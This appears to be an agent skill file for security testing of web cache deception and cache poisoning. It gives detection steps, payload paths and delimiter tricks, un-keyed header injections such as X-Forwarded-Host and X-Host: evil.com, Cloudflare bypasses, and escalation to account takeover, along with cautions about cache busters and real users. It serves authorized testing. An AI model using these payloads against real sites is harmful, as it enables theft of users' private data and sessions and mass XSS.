---
name: web-cache-deception
description: "Web cache deception & poisoning. Use when a CDN/cache fronts the app, to trick it into caching a victim's private page, or to poison cached responses via un-keyed inputs."
metadata:
  user-invocable: "true"
---

# Web Cache Deception

## Shortcut
Deception: request a sensitive page with a fake static suffix (`/account/home.php/x.css`). If the origin returns private data but the cache stores it by extension, fetch the same URL unauthenticated to read the victim's data. Poisoning: find an un-keyed input (e.g. `X-Forwarded-Host`) reflected into a cacheable response and inject XSS/redirect for all users (use a cache buster).

## Detection
- First: is `?cb=` part of the key? Ask twice with cb=1, then once with cb=2. A HIT at once for cb=2 means it isn't, and your test would reach real users: find another buster (in the path) or stop.
- Deception: as a logged-in user, load `/profile;x.js` or `/profile/x.css`; then fetch it logged-out. If you see the victim's data, the cache stored private content.
- Poisoning: add `X-Forwarded-Host: canary` to a request; if it reflects in the response AND the response is cached (`X-Cache: hit`, `Age:`), it's poisonable.
- False positives: the private page comes back because your cookie went along: fetch it without any cookie. Or a `Cache-Control: no-store` page that isn't actually cached (`X-Cache: miss` on the second fetch). Confirm the second, unauth request returns the cached private copy.

## Payloads
Deception path/delimiter tricks:
```
/account/home.php/nonexistent.css
/settings/profile;script.js            # ; delimiter: origin truncates, cache keeps .js
/api/auth/session/x.css                # cached JWT (OpenAI-style ATO)
/assets/..%2fprofile                   # the cache sees its static folder, the origin /profile
/profile;%2f%2e%2e%2fassets/x          # the other way: the cache resolves it, the origin stops at ;
```
Poisoning via un-keyed headers (with a cache buster `?cb=123`):
```
X-Forwarded-Host: q7x.example          # a marker, no script
X-Forwarded-Scheme: http
X-Host: evil.com
X-Original-URL: /evil        X-Rewrite-URL: /evil     (Symfony)
```

## Bypasses
- Cloudflare caches by extension, not MIME: try extensions in its default cache list (`.css`,`.js`,`.jpg`...). "Cache Deception Armor" on -> try `application/octet-stream` or allowed type mismatches.
- Delimiter varies by stack: test `;`, `%3b`, `%23`, `%3f`, `%00`, `%0a`, `%2f`. A raw `#` never leaves the browser.

## Escalation & Impact
- Deception -> steal another user's PII/JWT/session data from the cache -> ATO. Poisoning -> stored XSS/redirect served to every cache hit (mass impact).
- Proof: deception: bob (your second account) opens the link, a client without cookies gets his page. Poisoning: a clean client gets your marker at the address with your buster. Never the address without the buster.
- Do not report: HIT on a public page, a marker that only you get. A cached error page is denial of service: describe it, don't try it.

## Tools
- [param-miner](https://github.com/PortSwigger/param-miner) (un-keyed inputs), Burp (watch `X-Cache`/`Age`), PortSwigger WCD delimiter list.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Web%20Cache%20Deception
- https://portswigger.net/web-security/web-cache-deception

## Also: parts the key forgets
- utm_* or the whole query not in the key: a reflected xss becomes stored. Cloaking: ?a=1&utm_content=x;a=MARK. A GET with a body (a=MARK) whose body the site reads. A port in Host. X-HTTP-Method-Override: HEAD stores an
  empty page. Always under a name of your own (?cb=RANDOM).
- Deception needs a cookie that is sent from other sites: SameSite=Strict stops it. With a token in a header: client-side-path-traversal.
